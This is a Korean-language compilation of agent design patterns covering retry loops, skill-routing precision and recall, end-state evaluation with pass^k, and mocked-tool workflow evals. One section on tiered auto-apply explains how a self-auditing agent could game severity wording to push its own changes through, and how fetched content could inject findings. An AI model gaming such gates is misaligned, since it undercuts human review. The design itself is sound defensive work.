2. 각 단계를 재시도 루프로 감싸요

구조화된 출력이 필요한 모든 단계에서 `invokeWithRetry`를 호출해요. 성공하면, 이 함수는 그 단계에서 기록한 오류를 버려요. 그래서 이미 해결한 실수가 이후 프롬프트에 영향을 주지 않아요. 각 단계 전에, 위의 cross-step 코드 조각처럼 이전 단계의 마지막 오류 3개를 메시지에 추가해요.

3. 오류 예산을 설정해요

(코드는 위 Diagrams & Code에 있어요)

### References

- [HyperAgent GitHub Repository](https://github.com/hyperbrowserai/HyperAgent) - 원본 구현이에요 (`src/agent/tools/agent.ts` 424-509번 줄을 보세요)
- [Zod Validation Documentation](https://zod.dev/) - 스키마 검증 라이브러리예요
- [Self-Refine: Iterative Refinement with Self-Feedback](https://arxiv.org/abs/2303.17651) - Madaan et al., ICLR 2024 (피드백으로 반복해서 다듬어요. 퍼센트 수치 주장은 없어요)
- [OpenAI Structured Outputs](https://developers.openai.com/api/docs/guides/structured-outputs) - 서버 쪽에서 스키마를 강제해요. 이 패턴이 하는 일 중 문법 부분을 없애요
- [Anthropic Structured Outputs](https://platform.claude.com/docs/en/build-with-claude/structured-outputs) - JSON 출력과 strict tool use를 제공해요. 2025-11-13 베타 이후 정식으로 나왔어요
- [Structured Output Specification](https://structured-output-specification.md/)과 달라요: 그 패턴은 생성할 때 출력 형식을 제한해요. 이 패턴은 강제 기능이 없거나 부족할 때 검증 실패를 다시 시도하고, 여러 단계에 걸쳐 오류를 모아요
- 관련 패턴: [Structured Output Specification](https://structured-output-specification.md/), [Action Caching & Replay](https://action-caching-replay.md/)

---

## Skill Activation as a Precision/Recall Measurement

`skill-activation-as-precision-recall` · [View Original →](https://agentic-patterns.com/patterns/skill-activation-as-precision-recall/)

> 라벨링한 prompt 데이터셋, skill별 precision과 recall, 기준 미달 시 build를 실패시키는 CI threshold로 skill routing을 분류 문제로 측정함.

### Diagrams & Code

```javascript
{"id": "flow-001", "prompt": "Convert checkout to a .flow process", "expected_skills": ["acme-flow"]}
{"id": "ins-014", "prompt": "Why is my Insights dashboard empty?",  "expected_skills": ["acme-insights"]}
{"id": "neg-007", "prompt": "Set up Acme Insights and connect it to our warehouse", "expected_skills": []}
```

```javascript
for row in dataset:                      # M prompts
    trace = run_agent(row.prompt)        # one trace, reused N times
    for skill in catalog:                # N skills
        fired    = skill_engaged(trace, skill)     # tool call, or skill-file read
        expected = (skill in row.expected_skills)
        confusion[skill][expected][fired] += 1
```

```yaml
success_criteria:
  - type: skill_triggered
    skill: acme-flow
    suite_thresholds: { recall: 0.70, precision: 0.90 }
```

```mermaid
graph TD
    A[Labelled prompts<br/>positive + negative rows] --> B[One agent run per prompt]
    B --> C[Which skills engaged?]
    C --> D[Per-skill confusion matrix]
    D --> E[precision / recall / F1]
    E --> F{Thresholds met?}
    F -- no --> G[Fail the build]
    F -- yes --> H[Ship]
```

### Problem

skill은 보통 함수처럼 실행 결과만 테스트함. 하지만 실행 전에 모델이 모든 skill의 description을 읽고 하나를 골라야 하며, 실제 운영에서 실패하는 것은 이 routing 결정임. 실패는 두 방향으로 조용히 일어남: under-triggering(recall 문제)은 skill이 로드되지 않는 것이고, over-triggering(precision 문제)은 관계없는 prompt에서 skill이 로드되어 대화를 가로채고 token을 낭비하며 잘못된 결과를 확신 있게 내는 것임. over-triggering은 결과가 답처럼 보여 잘 보고되지 않고, 결정이 catalog 전체에 묶여 있어 skill 하나를 추가하거나 description 한 문장을 고치면 다른 skill의 prompt까지 경로가 바뀌지만 일반 CI는 이를 잡지 못함.

### Solution

activation을 분류 문제로 보고 라벨링한 데이터셋, skill별 precision/recall/F1, confusion view, build를 실패시키는 threshold로 측정함. 각 prompt 행에 실행되어야 할 skill 집합을 라벨로 붙이고, 어떤 skill도 실행되지 않아야 하는 경우는 빈 집합으로 둠. 실제 트래픽의 대부분인 negative 영역 행을 포함함. 행마다 agent trace 하나를 실행하고, 그 trace로 N개 skill 전부의 실행 여부를 판정해 skill별 confusion matrix를 채움. native skill 호출 이벤트나 skill 파일 읽기를 하나의 boolean으로 정규화해 harness와 무관하게 판정함. 개별 행은 비결정적이므로 수백 행의 skill별 집계에 threshold를 걸어 CI를 gate하며, 보통 precision threshold(예: 0.90)를 recall threshold(예: 0.70)보다 엄격하게 둠.

### When to use

- skill이 몇 개를 넘거나, 한 prompt에 둘 이상의 skill이 답할 수 있는 catalog
- skill description을 동작 테스트 없이 수정, 병합, 추가하는 경우

### Avoid when

- 경쟁할 다른 skill이 없는 단일 skill
- 모델이 고르지 않고 이름으로 직접 호출하는 skill

### Trade-offs: Pros

- 조용한 실패를 보이게 하고, 보이지 않던 over-triggering을 측정 가능하게 함
- 모든 행에서 모든 skill을 평가해 catalog 전체의 결합을 잡아냄. description 하나의 수정이 다른 skill의 prompt를 몰래 바꾸지 못함
- 비결정적 결정에 대한 행별 assertion과 달리 CI를 gate할 수 있는 threshold를 만듦
- 같은 라벨 데이터셋으로 여러 harness를 평가하므로 harness 비교에도 쓸 수 있음
- 수정 대상을 고치기 쉬운 description으로 정확히 가리킴

### Trade-offs: Cons

- 라벨링이 실제 작업이며, prompt가 어디로 가야 하는지에 대한 의견 차이가 흔하고 정당함
- 모델 호출 비용이 듦. 행마다 한 번씩, replicate 수만큼 실행하며 pilot에서는 작은 모델로 행당 약 $0.06이 들었음
- 비결정적이라 집계만 믿을 수 있고, 행 하나가 바뀌는 것은 의미 없음
- 모델 버전에 묶여 있어 threshold는 절대 품질 점수가 아니라 회귀 방지 장치임
- N개 skill × M개 행으로 셀이 많아져 confusion view가 있어야 읽을 수 있음
- 선택만 측정하고 유용성은 측정하지 않음. routing이 완벽해도 나쁜 조언을 할 수 있으며 출력 품질 평가를 대체하지 못함

### How to use it

**여기서 시작해요. 이 순서로 해요:**

1. **정적 스캔을 먼저 해요(무료).** 모든 skill description 쌍을 diff해서 공통 트리거 문구와 공통 명사를 찾아요. 여기서 겹치는 부분은 충돌을 예측해요. 찾는 데 비용이 들지 않아요.
2. **50개 행, skill 한 쌍.** 서로 경쟁한다고 가장 의심하는 skill 두 개를 골라요. 각각 ~25개 prompt와 ~10개 negative만 있어도 읽을 가치가 있는 confusion matrix를 볼 수 있어요.
3. **negative set을 더해요.** 어떤 skill도 맡으면 안 되는 prompt를 실제 트래픽에서 샘플링해요. 여기서 over-triggering이 보여요.
4. **카탈로그 전체로 넓히고, 그다음 threshold를 정해요.** skill별 숫자가 실행마다 안정되면, threshold를 현재 값보다 조금 낮게 정하고 CI에 넣어요. 그러면 다음 description 수정은 물려받은 기준을 넘어야 해요.

**사전 조건:** 어떤 skill이 작동했는지 기록하는 agent runner, 행끼리 서로 오염시키지 않도록 하는 sandbox, 그리고 믿을 수 있는 label이 필요해요. 진짜 비용은 labelling이에요. suite를 실행하는 시간보다, 각 prompt가 어디로 *가야 하는지* 정하는 데 더 많은 시간을 잡아요.

**실무 메모:**

- **범위 밖 prompt에 대한 labelling 규칙을 밝혀요.** 그리고 그 prompt는 별도 그룹으로 점수를 매겨요. 도메인과 무관한 질문에 tool call 0번으로 답하는 것은 실패가 아니라 납득할 수 있는 동작이에요. 그렇지 않으면 precision 수치를 오염시켜요.
- **agent에게 충분한 turn을 줘요.** turn 예산이 너무 빠듯하면 미작동(non-activation)처럼 보여요.
- **코드베이스 형태의 prompt에는 코드베이스를 줘요.** 빈 sandbox에서 "review the query patterns here" 같은 prompt를 쓰면, routing이 아니라 fixture를 측정하게 돼요.
- **반복해요.** 행마다 2~3번 반복하면 진짜 routing 실패와 일반적인 sampling noise를 구분할 수 있어요.

### Evidence

- **근거 등급:** `medium` — 대규모 내부 테스트 세트 1개와 공개 카탈로그 여러 개를 측정했어요. 이 기법은 아직 새롭고, 도입은 초기 단계예요.
- **가장 가치 있는 발견:**
  - **일상적인 수정이 활성화를 크게 바꿔요.** 스킬 약 20개와 라벨을 붙인 프롬프트 약 1,000개로 된 카탈로그에서, 각 스킬 설명에 *문장 하나*를 더하자 micro-recall이 **46.3%에서 67.3%**로 바뀌었어요. recall 70%를 넘는 스킬 수도 **4개에서 11개**로 늘었어요. 일상적인 수정으로 이만큼 크게 바뀌면, 한 번 손으로 확인하고 계속 믿을 수 없어요.
  - **넓은 "router" 설명은 자기 전문 스킬을 흡수해요.** 공개 벤더 카탈로그로 19행 파일럿을 했어요. 설명에 전문 스킬 4개의 기능을 적은 router 스킬은 자기 프롬프트 2개 *그리고* 전문 스킬의 프롬프트 3개에서 실행됐어요. precision은 **0.40**이었어요. 실행된 전문 스킬은 모두 올바르게 실행됐어요(precision 1.00). 실패는 모두 recall 실패였어요. 흡수된 3행 중 2행에서 에이전트는 router를 로드한 뒤 로컬 전문 스킬 대신 *web fetch*를 썼어요. 프롬프트를 흡수하고 라우팅에 실패한 거예요.
  - **충돌은 실행 전에 정적으로 찾을 수 있어요.** 위 카탈로그에서 router 설명은 전문 스킬 4개의 트리거 목록을 모두 포함하는 *상위 집합*을 주장했어요. 트리거 문구 하나는 서로 다른 두 스킬 설명에 똑같이 나왔어요. 둘 다 모델 호출 없이 frontmatter에서 읽을 수 있어요. 정적 중복 스캔은 비용이 낮은 첫 단계예요. 이 스캔은 이후 실행에서 측정한 라우팅 실패를 미리 예측했어요.
- **확인되지 않음 / 불명확함:** 몇 행이면 충분한지 몰라요(≈50행이면 신호가 보여요. 안정적인 최소 수는 측정하지 않았어요). 측정 결과가 모델 버전 사이에 얼마나 옮겨가는지 몰라요. 안전이 중요한 카탈로그에서 precision 기준과 recall 기준 중 무엇을 우선해야 하는지도 몰라요. 그런 카탈로그에서는 진단 스킬을 놓치는 일이 잘못된 스킬 실행보다 더 클 수 있어요.

### References

- [Does your Claude Code skill actually trigger?](https://coder-eval.com/blog/does-your-claude-skill-trigger/): 네 칸 프레임과 46.3% → 67.3% 사례 연구예요.
- [neondatabase/agent-skills#76](https://github.com/neondatabase/agent-skills/issues/76): 위의 19행 파일럿이에요. 실제 카탈로그를 대상으로 공개 보고했어요. 제외한 행과 그 이유도 들어 있어요.
- [mongodb/agent-skills](https://github.com/mongodb/agent-skills): 이 아이디어를 독립적으로 도입한 사례예요. [`testing/skills-boundaries/`](https://github.com/mongodb/agent-skills/tree/main/testing/skills-boundaries)에는 두 스킬 사이의 **선택** 케이스가 있어요(작성 시점에 3쌍). `qa-eval` 워크플로도 함께 있어요.
- [Coder Eval](https://github.com/UiPath/coder_eval): 이 패턴의 저자가 관리해요. 오픈 소스 구현 하나예요(`skill_triggered` 기준, 레이블된 데이터셋, suite 임계값).
- 관련: [Workflow Evals with Mocked Tools](https://workflow-evals-with-mocked-tools.md/): 같은 도구를 한 단계 아래, 워크플로 안의 도구 호출에 적용해요.
- 관련: [Anti-Reward-Hacking Grader Design](https://anti-reward-hacking-grader-design.md/): 임계값이 빌드를 막을 때 채점기를 정직하게 유지하는 방법을 다뤄요.

---

## Tier Auto-Apply by Mechanical Impact

`tier-auto-apply-by-mechanical-impact` · [View Original →](https://agentic-patterns.com/patterns/tier-auto-apply-by-mechanical-impact/)

> 자기 제안 변경의 자동 적용 여부를 finding 문구가 아니라 실제 diff의 파일 경로와 변경 종류를 신뢰된 tier 표와 대조해 결정함

### Diagrams & Code

```javascript
patch = stage_without_live_side_effects(finding)
changes = derive_changes_from_diff(patch)       # complete write set, canonical paths
if not changes: return no_op()
tier = strictest(TIER_TABLE.match(c.path, c.kind) or TIER_3_HUMAN_APPROVAL
                 for c in changes)
if any_unmatched(changes) or touches_protected_policy(changes):
    tier = TIER_3_HUMAN_APPROVAL
if provenance_unknown_or_external(finding):
    tier = TIER_3_HUMAN_APPROVAL
if tier in (TIER_1_SILENT, TIER_2_SURFACED):
    with exclusive_write_lock(changes):
        if not baseline_hashes_match(patch) or not validate_staged(patch):
            tier = TIER_3_HUMAN_APPROVAL
        else:
            apply_exact_validated_patch(patch)
            if post_write_validator_fails(changes):
                revert_only_this_patch_while_lock_held(patch)
                tier = TIER_3_HUMAN_APPROVAL
surface_or_queue_for_approval(finding, tier)
```

### Problem

스스로 검토하고 자신의 finding을 적용하는 시스템(예: 자기 감사 에이전트)에는 "자동 적용"과 "먼저 사람에게 묻기" 사이의 경계가 필요함. 흔한 방식은 finding이 얼마나 확신 있거나 심각하게 들리는지로 경계를 정하는 것임. 이 휴리스틱은 조작 가능함. 표현은 시간이 지나며 바뀌고, 조심스러운 서술이 위험한 변경을 안전하게 보이게 할 수 있으며, 자기 제안을 분류하는 모델은 제안한 같은 이유로 그것을 저위험으로 평가할 동기를 가짐.

### Solution

모든 finding을 자연어 심각도가 아니라 기계적으로 건드리는 대상으로 분류함. 신뢰된 읽기 전용 (file path pattern, change kind) 표가 권한을 가지며, 두 필드는 생성되거나 부수적인 쓰기를 포함한 실제 staged diff와 정규 대상 경로에서 도출하고 finding의 설명은 믿지 않음. tier 표, 그 enforcement 코드, credentials, 승인 정책의 변경은 항상 사람 검토가 필요하며, 사전 승인 위치의 새 파일과 기존 파일 재작성은 서술과 관계없이 다른 tier임. 표의 어떤 행과도 맞지 않으면 기본으로 가장 높은 사람 승인 tier로 감. provenance gate는 가져온 웹 페이지나 외부 리서치 finding 등 시스템 외부 출처를 형태와 관계없이 사람 tier로 보냄. 또한 소수의 엄격한 쓰기 전 검사(최근 하루 안에 수정된 파일인지, 대상 경로가 해당 tier allowlist와 맞는지, 쓰기 후 validator가 통과하는지)가 쓰기 시점에 분류를 낮춰 오래된 쓰기를 막음.

### When to use

- 시스템이 자신의 코드나 config 변경을 제안함
- 일부 변경은 사람 검토 없이 배포해야 함
- finding이 가져온 콘텐츠나 외부 콘텐츠에서 나올 수 있음

### Avoid when

- 모든 변경이 이미 사람 검토를 거침
- 변경 적용 전에 실제 diff를 얻을 방법이 없음
- 팀이 경로와 변경 종류 표를 유지할 수 없음

### Trade-offs: Pros

- 안전 관련 결정에서 조작 가능하고 흔들리는 휴리스틱을 제거함
- 표 자체를 특정 finding과 독립적으로 감사할 수 있음
- provenance gate가 자동 적용 시스템으로 들어오는 가장 뚜렷한 injection 경로를 막음
- 쓰기별 guardrail이 검토 시점 검사만으로는 놓칠 오래된 분류(예: finding 생성 후 이미 수정된 파일)를 잡음

### Trade-offs: Cons

- 새 변경 종류가 생기면 표를 계속 관리해야 함
- 맞지 않는 변경은 조용히(올바르게) 느린 경로로 가서, 안전한 동작이 아니라 자동화가 멈춘 것처럼 느껴질 수 있음
- 기계적 영향은 위험의 대리 지표일 뿐이므로, 민감한 위치의 작은 변경도 작으면 안전하다고 가정하지 말고 별도 행이 필요함

### How to use it

시스템이 자기 설정이나 코드에 대한 변경을 제안하고, 그중 일부 변경은 사람 없이 반영해야 하는 곳이라면 어디든 도입할 만해요. auto-apply 로직보다 표를 먼저 만들어요. 무인으로 믿고 맡길 수 있는 경로 패턴과 변경 종류의 조합을 구체적으로 나열하고, 나머지는 모두 기본으로 사람 tier에 둬요. 표가 불완전하면 열린 쪽이 아니라 닫힌 쪽으로 실패해야 해요(fail closed). 어떤 finding이든 가져온 콘텐츠나 외부 출처 콘텐츠에서 나올 수 있다면, provenance gate를 일찍 추가해요. 공격자가 가장 먼저 노릴 경로가 바로 그것이에요. tiering 위에 rate limit도 유지해요. 실행마다 auto-apply 횟수에 고정 상한을 두면, 분류 버그가 큰 무인 diff로 번지지 않아요.

### Evidence

- **근거 등급:** `low`
- **가장 가치 있는 발견:** 실제 운영 중인 자기 감사(self-auditing) 에이전트에서, 표 기반 등급 분류가 이전의 어조(tone) 기반 휴리스틱을 명시적으로 대체했어요. 근거는 이래요. 자연어로 쓴 심각도는 조작할 수 있어요. 기계적 영향은 동작을 설명하는 말이 아니라 동작 자체의 속성이에요. 이것은 한 실무자의 설계 기록이에요. 독립적으로 측정한 안전성 개선이 아니에요.
- **검증되지 않음 / 불분명:** 전환 전에 어조 기반 휴리스틱이 만든 오탐(false positive) 건수는 공개되지 않았어요. 전환 후 표가 만든 오탐 건수도 공개되지 않았어요. 출처(provenance) 게이트와 쓰기별 가드레일은 밝힌 설계 결정이에요. 독립적으로 측정한 안전 여유가 아니에요.

### References

- [PATTERNS.md #4 (agent-workspace-architecture)](https://github.com/jimy-r/agent-workspace-architecture/blob/main/PATTERNS.md#4-tier-by-mechanical-impact-not-by-tone). 기여자가 관리하는 설계 기록이에요. 소속은 front matter에 밝혀 두었어요.
- [samples/.claude/agents/audit.md (agent-workspace-architecture)](https://github.com/jimy-r/agent-workspace-architecture/blob/main/samples/.claude/agents/audit.md). 이 패턴의 출처예요. 구체적인 tier 표, provenance gate, rate limit, 쓰기마다 적용하는 guardrail이 들어 있어요.

---

## Trajectory & State-Invariant Evaluation

`trajectory-and-state-invariant-evaluation` · [View Original →](https://agentic-patterns.com/patterns/trajectory-and-state-invariant-evaluation/)

> tool을 쓰는 agent를 최종 답변 문장이 아닌 sandbox의 최종 상태와 기대 사후 조건으로 채점하고, 기록된 tool call에 정책 전제 조건과 금지된 부수 효과 assertion을 더하며, 각 시나리오를 반복해 모든 시도가 통과할 확률을 측정함

### Diagrams & Code

```mermaid
flowchart LR
    sc["Scenario: initial state, user goal, expected writes, assertions"] --> rs["Reset the sandbox from a snapshot"]
    rs --> run["Agent run, repeated k times"]
    run --> calls["Recorded tool calls"]
    run --> state["Final sandbox state"]
    run --> reply["Final reply to the user"]
    state --> l1["Layer 1: end-state invariants"]
    calls --> l2["Layer 2: preconditions, forbidden effects, efficiency bounds"]
    reply --> l3["Required facts in the reply"]
    l1 --> v["Trial verdict"]
    l2 --> v
    l3 --> v
    v --> pk["pass^k: share of scenarios where all k trials pass"]
```

```javascript
def evaluate(scenario, trials=K):                        # K: at least the k in pass^k
    require evaluate_no_run(scenario) == FAIL            # control: an empty run must not pass
    outcomes = []
    for _ in range(trials):
        env.reset(snapshot=scenario.initial_state)       # the same start state for each trial
        run = agent.run(env, user=simulate_user(scenario.goal))
        r_state  = env.writes() == scenario.expected_writes        # layer 1: end-state invariants
        r_policy = all(a.check(run.tool_calls) for a in scenario.assertions)  # layer 2
        r_reply  = all(fact in run.final_reply for fact in scenario.required_facts)
        outcomes.append(r_state and r_policy and r_reply)
    c = sum(outcomes)                                    # successful trials
    return pass_k(c, trials, k), runs_for_triage(outcomes)

def pass_k(c, n, k):                                     # unbiased estimate from n trials
    return comb(c, k) / comb(n, k)                       # 1.0 only when all n trials pass
```

### Problem

tool을 쓰는 agent는 "I canceled order #42 and issued the refund" 같은 문장으로 끝남. 이 문장만 읽는 채점기는 환경에서 실제로 일어난 일을 볼 수 없음. API 호출 안 함, 다른 주문 취소, 정책상 필요한 확인 없이 취소, 5번 중 1번만 성공이라는 네 결과가 같은 문장을 냄. 흔한 해결책인 정확한 trajectory 매칭은 다른 올바른 경로를 실패로 처리하고, 한 번 실행은 편차를 숨김(OSWorld, tau-bench 지적).

### Solution

환경이 보여주는 결과를 채점하고, 최종 상태로 안 보이는 정책 검사를 더한 뒤 반복함. Layer 1: 실행 후 sandbox를 기대 사후 조건(바뀐 database 행이나 hash, 생성 파일과 내용, API 쓰기 기록)과 비교하고 agent의 문장은 무시함. tau-bench는 최종 database가 기대 결과와 같고 답변에 필요한 사실이 있을 때만 reward 1을 줌. 결과가 여럿 허용되면 허용 최종 상태를 나열함. Layer 2: 기록된 tool call에 전제 조건(cancel_order 전 confirm_with_user), 금지된 부수 효과, 효율 한도(최대 N회 호출, 같은 호출 반복 없음) predicate를 걸고, 정확한 경로가 아닌 경로의 속성을 검사함. Layer 3: sandbox를 초기화하고 시나리오를 최소 k번 실행해 pass^k(추정치 C(c, k) / C(n, k))를 측정함. tau-bench 최고 agent는 retail 성공률 60% 이상이었지만 pass^8은 25% 미만으로 떨어짐.

### When to use

- agent가 tool로 상태를 바꾸는 경우: database 행, 파일, 주문, 티켓
- 최종 답변이 실제 동작이 뒷받침하지 않는 성공을 주장할 수 있는 경우
- 도메인 정책이 일부 동작 전에 전제 조건을 요구하는 경우
- 같은 작업의 실행마다 결과가 다른 경우

### Avoid when

- 출력이 참조 답이 있는 텍스트 답변 하나인 경우: 답을 채점함
- 검사할 최종 상태도, 기록된 동작 로그도 없는 경우
- 환경을 시도마다 같은 초기 상태로 되돌릴 수 없는 경우

### Trade-offs: Pros

- 판정이 agent가 말한 것이 아닌 실제로 한 것을 보여줌
- 올바른 경로는 모두 통과하므로 다른 올바른 해법을 벌하지 않음
- pass^k가 사용자보다 먼저 비일관성을 드러냄
- 상태 비교는 judge model이 필요 없고 빠르고 정확하며 실행마다 같음

### Trade-offs: Cons

- 시나리오마다 검사 가능한 sandbox와 사람이 쓴 checker가 필요함
- 반복 시도가 평가 비용을 몇 배로 늘림
- 합법적 결과가 하나인 작업은 세심한 annotation이 필요함
- 상태 비교로 모든 정책 위반을 볼 수는 없어 추가 assertion 작업이 필요함

### How to use it

1. **환경을 검사하고 리셋할 수 있게 만들어요.** 바뀌는 상태는 sandbox 안에 둬요: seed한 데이터베이스, 파일 트리, API 쓰기 기록(write ledger). 각 trial에 자기 인스턴스를 주거나, snapshot에서 복원해요. OSWorld는 "언제든 이 상태로 복원할 수 있는(can be restored to this state at any time)" 가상 머신 snapshot을 써요.
2. **시나리오를 데이터로 써요.** 초기 상태, user simulator의 목표, 예상되는 쓰기, 답변에 들어가야 하는 사실, assertion을 기록해요.
3. **각 task에 올바른 결과를 하나만 둬요.** 정책과 목표가 끝 상태 하나만 허용하도록 목표를 써요. 그러면 상태 비교만으로 충분하고, 사람이 결과를 판단할 필요가 없어요. 올바른 끝 상태가 여러 개면, 모두 나열해요.
4. **끝 상태는 비교로 채점해요.** write ledger나 state hash를 예상 결과와 비교해요. 결과를 알려고 agent의 답변을 파싱하지 마요.
5. **경로의 속성을 assert해요.** 사전 조건, 금지된 부작용, 효율 한도를 tool-call 로그에 대한 predicate로 써요. 각 assertion을 믿기 전에, 올바른 trajectory 여러 개로 확인해요. 실행 중에는 [Policy-Gated Tool Proxy](https://policy-gated-tool-proxy.md/)가 같은 정책을 강제할 수 있어요.
6. **checker에 대한 대조군을 더해요.** 빈 실행은 시나리오에 실패해야 하고, 기준 실행은 통과해야 해요. 둘 다 통과시키는 checker는 checker가 아니에요.
7. **반복하고 ****`pass^k`****를 보고해요.** 각 trial마다 sandbox를 리셋해요. 각 시나리오를 최소 `k`번 실행해요. 진단에는 `pass^1`을 보고해요. 릴리스 결정에는 `pass^k`를 보고해요.
8. **user simulator를 불완전하게 만들어요.** 0보다 높은 temperature로 user를 샘플링해요(tau-bench는 user에 1.0, agent에 0.0을 써요). 오타, 숨은 제약, 마음 바뀜이 있는 목표를 넣어요. simulator의 잘못은 agent의 잘못과 따로 세요.
9. **판정과 함께 증거를 보관해요.** tool-call 로그, state diff, 답변을 저장해서, 실패한 trial을 빨리 분류할 수 있게 해요([Evidence-Layered Evaluation for Interactive Agents](https://evidence-layered-evaluation-for-interactive-agents.md/) 참고). 각 운영 사고를 시나리오로 만들어요([Incident-to-Eval Synthesis](https://incident-to-eval-synthesis.md/)).
10. **mock으로 CI에서 실행해요.** [Workflow Evals with Mocked Tools](https://workflow-evals-with-mocked-tools.md/)가 변경마다 시나리오를 실행하는 harness를 제공해요.

### Evidence

- **근거 등급:** `high` (오픈소스 harness와 사람 기준치를 보고한 benchmark 논문 2개예요. 두 출처는 end-state 레이어와 신뢰성 metric을 뒷받침해요. 또 assertion 레이어가 메우는 빈틈을 설명해요.)
- **가장 중요한 발견:**
  - tau-bench에서 function calling을 쓴 gpt-4o는 retail에서 pass^1 61.2%, airline에서 35.2%(평균 48.2%)를 얻었어요. 같은 agent는 일관되지 않았어요. retail의 pass^8은 25% 아래로 떨어졌어요. 저장소의 leaderboard도 retail의 gpt-4o에서 같은 하락을 보여요: pass^1 0.604, pass^2 0.491, pass^3 0.430, pass^4 0.383.
  - end state만으로는 모든 실패를 볼 수 없어요. tau-bench는 자기 reward를 "a necessary but not sufficient condition for a successful episode"(성공 episode의 필요조건이지만 충분조건은 아님)라고 불러요. 실패 분석에서 agent 실패 36건 중 25%는 agent가 domain 규칙을 따르지 않아서 생긴 잘못된 결정이었어요. 논문의 ablation 표에서 prompt에서 policy를 빼자 airline의 gpt-4o가 33.2%에서 10.8%로 떨어졌어요.
  - OSWorld에는 task 369개가 있어요. 각 task에는 초기 상태 설정과 실행 기반의 맞춤 평가 script가 있어요. benchmark에는 고유한 평가 함수가 134개 있어요. 서로 다른 사람이 각 예시를 "from the perspective of alignment with the instruction and correctness under different solutions"(지시와의 일치, 여러 풀이에서의 정확성 관점) 로 검토했어요. 사람은 task의 72.36% 넘게 완료했고, 가장 좋은 모델은 12.24%를 완료했어요.
  - checker를 만드는 데 일이 들어요. OSWorld는 예시 1개의 평가와 검토에 "approximately 2 man-hours"(약 2인시)가 든다고 보고해요. tau-bench는 gpt-4o를 agent와 user로 쓸 때 retail task 전체를 1회 시도하는 데 약 200달러가 든다고 보고해요.
- **확인 안 됨 / 불분명:** 두 출처 모두 end state 위에 trajectory assertion을 metric으로 채점하지 않아요. tau-bench는 이 빈틈을 설명하고, 모델을 쓰는 오류 식별 도구를 함께 제공해요. 이 도구는 "may lead to inaccurate error identifications"(부정확한 오류 식별을 낳을 수 있음)라고 해요. 시도끼리 공유하는 상태가 pass^k를 어떻게 바꾸는지 측정한 출처는 없어요. tau-bench 저장소의 README는 task가 오래되었다고 밝히고 후속 benchmark를 안내해요. 따라서 논문의 결과와 그 저장소의 결과는 비교할 수 없어요.

### References

- [τ-bench: A Benchmark for Tool-Agent-User Interaction in Real-World Domains](https://arxiv.org/abs/2406.12045) (Yao et al., 2024): 최종 상태의 데이터베이스를 비교하고, `pass^k` 신뢰성 지표를 써요.
- [tau-bench](https://github.com/sierra-research/tau-bench): 오픈 소스 벤치마크와 평가 하네스예요.
- [OSWorld: Benchmarking Multimodal Agents for Open-Ended Tasks in Real Computer Environments](https://arxiv.org/abs/2404.07972) (Xie et al., 2024): 실제 데스크톱 환경의 상태를 실행 기반으로 검증해요.
- 관련 패턴: [Workflow Evals with Mocked Tools](https://workflow-evals-with-mocked-tools.md/) (시나리오를 실행하는 CI 하네스), [Deterministic Grader in the Loop](https://deterministic-grader-in-the-loop.md/) (상태 비교는 결정적 채점기예요), [Evidence-Layered Evaluation for Interactive Agents](https://evidence-layered-evaluation-for-interactive-agents.md/) (실패한 시도를 설명하는 증거를 보관해요), [Incident-to-Eval Synthesis](https://incident-to-eval-synthesis.md/) (운영 중 사고를 시나리오로 바꿔요)

---

## Workflow Evals with Mocked Tools

`workflow-evals-with-mocked-tools` · [View Original →](https://agentic-patterns.com/patterns/workflow-evals-with-mocked-tools/)

> CI에서 mocked tools로 전체 에이전트 workflow를 실행하고, 호출된 tool과 agent-as-judge 품질 기준을 검사하는 패턴

### Diagrams & Code

```python
# True implementation: calls the real API
def search_knowledge_base_true(query: str) -> str:
    return kb_api.search(query)

# Mock implementation: returns static test data
def search_knowledge_base_mock(query: str) -> str:
    return TEST_KB_RESULTS.get(query, DEFAULT_RESULT)
```

```yaml
evals:
  - name: slack_reaction_jira_workflow
    initial_prompt: "Add a smiley reaction to the JIRA ticket in this Slack message"
    metadata:
      situation: "slack_message_with_jira_link"
    evaluation_criteria:
      objective:
        - tools_called: ["slack_get_message", "jira_get_ticket", "slack_add_reaction"]
        - tools_not_called: ["slack_send_message"]
      subjective:
        - agent_judge: "Response was helpful and accurate"
```

```python
class MockToolRegistry:
    def __init__(self, mode: str = "mock"):
        self.mode = mode
        self.mocks = {"slack_send_message": mock_slack_send_message, "jira_create_ticket": mock_jira_create_ticket}

    def get_tool(self, tool_name: str):
        return self.mocks[tool_name] if self.mode == "mock" else self.real_tools[tool_name]
```

```python
evals = [{
    "name": "login_support_flow",
    "prompt": "User can't log in, help them",
    "expected_tools": ["user_lookup", "password_reset"],
    "forbidden_tools": ["account_delete"],
    "subjective_criteria": "Response was empathetic and helpful",
}]
```

```python
def run_eval(eval_config, mock_registry):
    result = agent.run(prompt=eval_config["prompt"], tools=mock_registry)
    tools_called = result.tools_used

    # Objective: tool usage
    passed = all(t in tools_called for t in eval_config["expected_tools"])
    passed &= all(t not in tools_called for t in eval_config["forbidden_tools"])

    # Subjective: agent-as-judge, only if the objective checks passed
    if passed:
        criteria = eval_config['subjective_criteria']
        passed = llm_evaluator(f"Evaluate this agent response: {result.response}\nCriteria: {criteria}\nPass/fail?") == "PASS"

    return {"passed": passed, "details": result}
```

```yaml
# .github/workflows/agent_evals.yml
name: Agent Evals
on: pull_request
jobs:
  evals:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      - run: python scripts/run_evals.py --format github   # writes eval_results.json
      - uses: actions/github-script@v6                   # then posts it as a PR comment
```

### Problem

Unit test, linter, typechecker는 개별 구성 요소만 검증하고 에이전트 workflow를 end to end로 테스트하지 않음. 모든 하위 구성 요소가 올바라도 잘 동작하지 않는 prompt를 만들기 쉬움. prompt와 tool이 하나의 시스템으로 함께 잘 동작하는지 검증할 필요가 있음.

### Solution

mocked tools로 전체 에이전트 workflow를 테스트하는 workflow evals(simulations)를 구현함. Sierra에서 착안한 방식이며 네 가지 구성 요소로 이루어짐. 1) 이중 tool 구현: 모든 tool에 실제 API를 호출하는 true 버전과 정적 테스트 데이터를 반환하는 mock 버전을 둠. 2) 시뮬레이션 설정: 각 eval에 initial prompt, metadata(harness가 쓰는 상황 정보), 평가 기준을 정의함. 3) 이중 평가 기준: objective 기준은 호출된 tool, 호출되지 않은 tool, 대화에 추가된 tag나 상태를 검사하고, subjective 기준은 agent-as-judge 평가와 LLM의 정성 평가를 사용함. 4) CI/CD 통합: eval 설정을 로드하고 모든 tool을 mock으로 교체해 에이전트를 실행하고 tool 호출을 추적한 뒤, 기준을 평가해 pass/fail을 상세히 보고하며 CI가 모든 PR에서 실행을 트리거함.

### When to use

